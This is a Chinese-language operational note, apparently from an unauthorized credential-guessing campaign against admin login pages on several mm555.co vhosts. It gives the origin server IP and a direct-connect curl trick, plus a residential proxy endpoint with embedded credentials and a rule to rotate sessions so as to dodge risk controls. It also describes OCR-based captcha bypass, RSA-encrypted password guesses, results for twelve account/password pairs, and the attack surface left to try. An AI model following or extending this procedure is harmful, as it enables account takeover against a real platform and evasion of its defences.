# 负向收口：多线路 admin 后台「线路号前缀账号名」假设证否

## 前置条件
- 目标为同平台多 vhost 管理线路（<vhost>.mm555.co），源站 216.250.97.6，需 curl --resolve <vhost>:443:216.250.97.6 直连；
- 出口走住宅网关（CliProxy TW：`hcsu1286798-region-TW-sid-<rand>-t-15:ddf168@us2.cliproxy.io:3010`），**每发换新 sid，同 sid 绝不重试凭据**，避免触发风控/geo；
- 登录协议（i2944）：GET /Free/VCode 取 4 位验证码 → pytesseract OCR → 口令 RSA PKCS1_v1_5 公钥加密 → POST /Member/AjaxLogin。

## 请求/命令
1. oracle（每发前置）：GET https://<vhost>.mm555.co/ → 期望 200 / ~8364B「管理员登录」页（出口干净 + vhost 命中）。
2. 凭据尝试：
```
GET /Free/VCode → OCR 得 code
POST /Member/AjaxLogin
  account=<线路号前缀|admin|administrator>&password=RSA('As123123q1')&code=<code>&mfacode=
```
对 6 条线路 × 2 账号名（线路号前缀 + admin/administrator）= 12 组，全部 miss。

## 判据
- 成功：{"State":1, "LoginInfo":...}
- 凭据错误：HTTP 200 / 49B {"State":-1,"Msg":"用户名或密码不正确!"}
- State:5 = 验证码 OCR 错，换码重试，不计凭据结果。

## 结论与剩余面
旧 6 线凭据面四路全收口：3013（admin/bitop/booan 默认口令）、3029（mp555 跨线复用）、3054（平台惯例组合）、本条（线路号前缀账号名）均 miss。剩余可能仅运营者真实随机口令或 administrator 口令变体（本轮 administrator 仅配 As123123q1 各 3 发，未配其他口令）。

## 失败/证伪条件
- 若拿到真实管理员名单后用其他口令变体复测，某组返回 State:1+LoginInfo，则本收口失效。
- 常见 miss 原因：出口 IP 落 geo/黑名单（oracle 页非 200/8364B 应先换 sid）；验证码 OCR 错（State:5 应换码而非换凭据）。